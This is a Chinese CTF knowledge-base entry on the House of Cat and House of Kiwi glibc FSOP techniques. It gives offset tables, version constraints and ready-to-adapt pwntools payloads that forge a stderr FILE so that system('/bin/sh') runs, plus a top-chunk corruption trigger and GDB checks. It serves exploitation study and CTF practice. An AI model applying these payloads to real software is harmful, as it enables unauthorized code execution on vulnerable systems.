---
id: glibc-house-of-cat-and-kiwi
title: "House of Cat 与 House of Kiwi：__malloc_assert、stderr 和 _IO_file_sync 触发链"
category: 02-Pwn
subcategory: fsop
summary: "利用 malloc 断言失败后的 stderr 刷新，或伪造宽流 FILE，经合法 vtable 内偏移触发函数指针。"
glibc_versions: [">=2.31", "<=2.35"]
arch: [amd64]
platform: [linux]
primitives: [libc-leak, arbitrary-write, heap-write]
provides: [code-execution, fsop, io-call-primitive]
mitigations_bypass: [full-relro, vtable-check]
reliability: medium
verified_on: []
tags: [glibc-2.35, house-of-cat, house-of-kiwi, __malloc_assert, stderr, _IO_file_sync, _IO_file_jumps, _IO_wfile_jumps, _IO_wfile_seekoff, fsop, vtable-check]
sources:
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/README.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/libc.so.6"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/io-file/fsop.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/libc-protections.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

**版本矩阵**

| glibc | `__malloc_assert` 行为 | 可用触发 |
|---|---|---|
| 2.23–2.35 | 先 `__fxprintf(NULL, ...)`，再 `fflush(stderr)`，最后 `abort()` | `stderr` 刷新链；Kiwi 与 Cat 的 assert 变体 |
| 2.36 | 改为 `__libc_message(do_abort, ...)`，不再调用 `fflush(stderr)` | assert 链失效；仍可走 `exit` 的 `_IO_flush_all_lockp` |
| 2.37+ | 删除 `__malloc_assert` | 只能走其他 IO 触发器（如显式 `fflush`/退出刷新） |

| 技巧 | 触发入口 | vtable 处理 | 最终调用点 |
|---|---|---|---|
| House of Kiwi（直接写法） | `__malloc_assert` → `fflush(stderr)` | 覆写 `_IO_file_jumps+0x60`（`__sync`）为 `system`/one-gadget | `_IO_SYNC(stderr)`；`RDI=stderr` |
| House of Kiwi（栈迁移） | 同上 | `_IO_file_jumps+0x60 = setcontext+61` | `RDX` 需指向可写 mcontext（目标构建要 GDB 确认） |
| House of Cat（assert 变体） | `stderr` 伪 FILE + assert | `vtable = _IO_wfile_jumps - 0x18`，使 `__sync` 槽落到 `+0x48` 的 `_IO_wfile_seekoff` | `_IO_wfile_seekoff → _IO_switch_to_wget_mode → _IO_WOVERFLOW` |
| House of Cat（exit/FSOP 变体） | `_IO_list_all` 伪 FILE + return/exit | `vtable = _IO_wfile_jumps + 0x30`，使 `__overflow` 槽落到 `+0x48` | 同上，且 `fp->_mode>0` 时经过宽流判断 |

**关键槽位与字段（x86_64，2.35–2.38）**

| 对象/槽 | 偏移 | 说明 |
|---|---:|---|
| `_IO_file_jumps.__sync` | 0x60 | `fflush(non-NULL)` → `_IO_SYNC(fp)` 的落点 |
| `_IO_wfile_jumps.__overflow` | 0x18 | 正常宽流 overflow 槽 |
| `_IO_wfile_jumps.__seekoff` | 0x48 | Cat 借用该函数进入 `_IO_switch_to_wget_mode` |
| `_IO_wfile_jumps.__sync` | 0x60 | 与 `_IO_file_jumps.__sync` 独立 |
| `FILE._mode` | 0xc0 | Cat 的 exit 分支要求 `>0` |
| `FILE._wide_data` | 0xa0 | 指向伪宽流数据 |
| `FILE._lock` | 0x88 | `fflush`/`__fxprintf` 会访问，必须可写 |
| `FILE.vtable` | 0xd8 | 普通 vtable，必须通过 `_IO_vtable_check` |
| `wide_data._IO_write_base` | 0x18 | Cat 中设为 0 |
| `wide_data._IO_write_ptr` | 0x20 | Cat 中必须大于 base；也用于传递 setcontext 的 `RDX` |
| `wide_data._wide_vtable` | 0xe0 | 不受普通 vtable 检查约束的宽表 |
| `wide_vtable.__overflow` | 0x18 | Cat 的最终回调槽（不是 0x68） |

**触发条件**

- 需要一个任意写原语：把 `_IO_file_jumps+0x60` 指向 gadget，或者替换 `_IO_2_1_stderr_`/`stderr` 指向的伪 FILE。
- Kiwi 直写要求目标进程里 `_IO_file_jumps` 所在段可写。本机 2.38 的 libc 该地址位于 `.data.rel.ro`，被 `GNU_RELRO` 覆盖；目标若同样只读，直接写会 SIGSEGV，应改用 Cat 的“段内偏移”方案。
- Cat 需要 `_IO_wfile_jumps±offset` 落在 `__libc_IO_vtables` 内；`-0x18` 与 `+0x30` 必须用精确 libc 的 vtable 基址计算，不是相对 `_IO_2_1_stdout_` 算。
- `__malloc_assert` 典型触发是破坏 top chunk 后请求更大块：`sysmalloc` 的 `assert((old_top == initial_top(av) && old_size == 0) || (old_size >= MINSIZE && prev_inuse(old_top) && ((old_top+old_size) & (pagesize-1)) == 0))` 失败。把 top size 改成 `0x101`（>=MINSIZE、PREV_INUSE=1、页尾不对齐）再 `malloc(0x2000)` 即可。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **Kiwi 的本质是“让 `_IO_SYNC` 调用任意指针”**：`fflush(stderr)` 在非 NULL 参数路径中经 `IO_validate_vtable(stderr->vtable)`，然后取 `vtable+0x60`。只改这个槽和 `stderr` 的头部字符串，就能把 `RDI=stderr` 交给 `system`；也可写 one-gadget，但需要满足其寄存器/栈约束。
2. **Kiwi 直写 vtable 表的边界**：2.26+ 的 vtable 检查要求指针落在合法段内，但它**不要求指向跳转表起始**。因此 House of Cat 将 `vtable` 设为 `_IO_wfile_jumps-0x18`（让 `+0x60` 落到 `+0x48`）或 `_IO_wfile_jumps+0x30`（让 `+0x18` 落到 `+0x48`），仍可通过检查。两者都把“写目标”从只读 vtable 段转移到可写的 FILE/堆结构上。
3. **Cat 的两跳细节**：`_IO_wfile_seekoff(fp, ...)` 在“正在写”时调用 `_IO_switch_to_wget_mode(fp)`；后者比较 `wide_data->_IO_write_ptr > wide_data->_IO_write_base`，重点在比较前把 `RDX` 加载为 `wide_data->_IO_write_ptr`，然后经 `wide_data->_wide_vtable->__overflow(fp, WEOF)` 调用。将 `wide_vtable+0x18 = system` 时，`RDI=fp`；将 `wide_vtable+0x18 = setcontext+61` 且 `write_ptr` 设为 frame 地址时，`RDX=frame`，正好满足 setcontext+61 的输入约定。
4. **Cat 的断言路径与退出路径只差普通 vtable 偏移**：assert 路径通过 `_IO_SYNC` 取 `+0x60`，故用 `_IO_wfile_jumps-0x18`；exit 路径通过 `_IO_OVERFLOW` 取 `+0x18`，故用 `_IO_wfile_jumps+0x30`。调用目标均为 `_IO_wfile_seekoff`。若混用偏移，会在 `fflush` 里命中不相关槽或直接 vtable 校验失败。
5. **`_mode` 的路径分叉**：`_IO_flush_all_lockp` 对 `_mode<=0` 检查 FILE 写指针；Cat 的 exit 变体设在堆上的伪 FILE 时通常设 `_mode=1`，让它走 `wide_data` 的 `write_ptr > write_base` 分支。assert 路径不靠 `_IO_flush_all_lockp`，但设 `_mode=1` 不冲突；`_IO_wfile_seekoff` 还依赖调用者传入的 mode 参数，通常需在目标 2.35 构建上用 GDB 确认该分支。
6. **`_lock` 与 `__fxprintf`**：`__malloc_assert` 在 `fflush(stderr)` 前会执行 `__fxprintf`，它可能访问 `stderr->_lock`。伪 FILE 的 `_lock` 必须是有效可写地址；用 `_IO_2_1_stderr_` 原地覆盖时不要把原锁指针改成坏值，否则还没到目标调用点就先崩。
7. **不要覆盖 `stderr` 指针却不保持对象有效**：若把全局 `stderr` 指针改到堆上，`__fxprintf` 和 `fflush` 都会使用该伪对象；至少保证 `_lock`、`_mode`、`_wide_data`、vtable 都可用。更保守的是只覆盖 `_IO_2_1_stderr_` 的内容，保持 `stderr` 变量不变。
8. **退出路径必须真的 flush**：`_exit` 不执行 `__run_exit_handlers`；`abort()` 会经过 `__malloc_assert`→`_IO_cleanup` 相关路径，不等价于普通 exit。House of Kiwi 的 assert 技巧本质是把 allocator 错误变成一次 `fflush(stderr)`，不是让坏块正常分配。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**House of Cat：断言路径的伪 stderr（把 `_wide_data` 放在堆上）**

```python
from pwn import flat, p64, p32

def build_cat_fp(fp_addr, wide_addr, wide_vtable_addr, system_addr):
    wv = flat({0x18: p64(system_addr)}, filler=b"\x00", length=0xa8)  # __overflow
    wd = flat({
        0x18: p64(0),                # _IO_write_base
        0x20: p64(1),                # > base；system 路径可任意大
        0xe0: p64(wide_vtable_addr), # _wide_vtable
    }, filler=b"\x00", length=0xe8)
    fp = flat({
        0x00: b"/bin/sh\x00",
        0x88: p64(wide_addr + 0x80), # 可写 lock（示例）
        0xa0: p64(wide_addr),        # _wide_data
        0xc0: p32(1),                # _mode > 0
        0xd8: p64(libc.sym["_IO_wfile_jumps"] - 0x18),  # __sync -> seekoff
    }, filler=b"\x00", length=0xe0)
    return fp, wd, wv

# fp/wd/wv 各自写入可写堆地址；最后覆盖 _IO_2_1_stderr_ 或 stderr 指针
# write(libc.sym["_IO_2_1_stderr_"], fp)
# trigger: 破坏 top chunk -> __malloc_assert -> fflush(stderr)
```

**House of Cat：exit/FSOP 路径（`_IO_OVERFLOW` 槽）**

```python
# 其余字段与上面相同，仅普通 vtable 改成：
#   fp.vtable = libc.sym["_IO_wfile_jumps"] + 0x30   # __overflow -> seekoff
# 再把 write(libc.sym["_IO_list_all"], p64(fp_addr))，随后 exit()/main return。
```

**House of Kiwi：直接改 `_IO_file_jumps.__sync`（仅表可写时）**

```python
write(libc.sym["_IO_file_jumps"] + 0x60, p64(libc.sym["system"]))
write(libc.sym["_IO_2_1_stderr_"], b"/bin/sh\x00")

# 破坏 top 后触发 sysmalloc 的 assert；例如已知 top 地址时：
write(top_addr + 8, p64(0x101))  # MINSIZE 以上、页尾不对齐、PREV_INUSE=1
add(0x2000)                      # 请求超过被改小的 top -> sysmalloc -> __malloc_assert
```

**GDB：确认路径和 vtable/shift**

```gdb
b __malloc_assert
b _IO_wfile_seekoff
b _IO_switch_to_wget_mode
b *(_IO_switch_to_wget_mode+0x25)
x/4gx (void *)_IO_wfile_jumps
info proc mappings
```

**C：在 2.31–2.35 上观察 assert 触发条件（top 地址需由题目堆布局确定）**

```c
#include <stdlib.h>
#include <stdint.h>
#include <stdio.h>

int main(void) {
    setvbuf(stderr, NULL, _IONBF, 0);
    char *p = malloc(0x500);
    uintptr_t top = (uintptr_t)p + 0x510; /* 替成实际 top chunk 地址 */
    *(uintptr_t *)(top + 8) = 0x101;      /* 破坏 top size */
    (void)malloc(0x2000);                 /* 触发 sysmalloc/assert */
    return 0;
}
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| 在 2.36+ 仍等 `__malloc_assert` | 只得到 `Fatal glibc error`，没有执行 `fflush(stderr)` | 改用普通 `exit`/`return` 的 Cat 路径；或显式调用 `fflush(stderr)`（若有） |
| 直写 `_IO_file_jumps+0x60` 段错误 | 写只读页失败；或 `invalid stdio handle` | 用 `vmmap`/`info proc mappings` 查 RELRO；改走 Cat 的合法段内偏移 vtable |
| vtable 指针偏移算错 | 在 `fflush` 中进入无关函数或 abort | 用精确 `_IO_file_jumps`/`_IO_wfile_jumps` 基址重算 `±0x18/±0x30`；不要用 stdout 地址作基址 |
| Cat 的 `wide_data` 条件不满足 | `_IO_switch_to_wget_mode` 不调用 `__overflow` | 设 `wide_data+0x18=0`、`wide_data+0x20=1`；exit 路径还设 `mode=1` 并验证调用者的 mode 参数 |
| `_lock` 或 stderr 对象被写坏 | 在 `__fxprintf`/`fflush` 中提前崩溃 | 保留/设置有效 `_lock`；不要用过短覆盖破坏 stderr 对象；必要时原地改 `_IO_2_1_stderr_` |
